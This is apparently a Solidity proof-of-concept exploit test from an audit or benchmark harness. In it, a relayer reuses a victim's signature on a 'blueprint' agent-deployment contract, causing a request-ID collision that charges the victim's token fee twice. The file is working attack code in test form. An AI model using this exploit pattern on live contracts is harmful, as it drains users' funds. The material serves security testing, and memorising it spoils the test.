// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L03_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant RELAYER = address(0xBEEF);
    bytes32 private constant P = keccak256("project");
    string private constant PROPOSAL = "proposal";
    string private constant SERVER1 = "https://a";
    string private constant SERVER2 = "https://b";

    function _setup(address user) private {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(P, PROPOSAL, SERVER2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address user = vm.addr(PK);
        _setup(user);

        _victim(user);
        _attacker(RELAYER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithToken(P, PROPOSAL, address(0), SERVER1, address(mockToken));

        bytes memory sig = _sign();
        vm.prank(RELAYER);
        bytes32 req2 = blueprint.createAgentWithTokenWithSig(
            P, PROPOSAL, address(0), SERVER2, address(mockToken), sig
        );

        assertEq(req1, req2, "requestID collision");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 200e18, "both fees charged");
        assertEq(mockToken.balanceOf(user), 800e18, "victim paid twice");
    }
}
